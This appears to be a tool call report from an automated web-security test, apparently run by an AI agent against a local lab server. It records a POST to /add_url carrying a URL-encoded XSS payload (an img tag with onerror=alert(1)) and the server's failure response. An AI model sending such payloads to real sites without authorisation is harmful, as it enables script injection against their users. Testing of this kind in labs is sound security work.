# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: xss_payload2_submit_body
- **Call ID**: 3Kuu7HOuJzLQnZeY64YS8sg75Ub

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:5003
body: url=http%3A%2F%2F127.0.0.1%3A5003%2F%3Fx%3D%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E
concurrent: 1
content-type: application/x-www-form-urlencoded
delay-seconds: 0
https: auto
max-body-size: 2048
method: POST
paths: /add_url
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 1, Delay: 0.00s, Timeout: 10s
[info] Starting sequential batch requests...
[info] [1/1] /add_url -> Status: 200, Size: 61 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-204605755.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /add_url
Status: 200
Size: 61 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 14:20:04 GMT
Content-Type: application/json
Connection: close
Content-Length: 61

{
  "message": "Error in saving URL..",
  "success": false
}



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /add_url                                           200      61        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
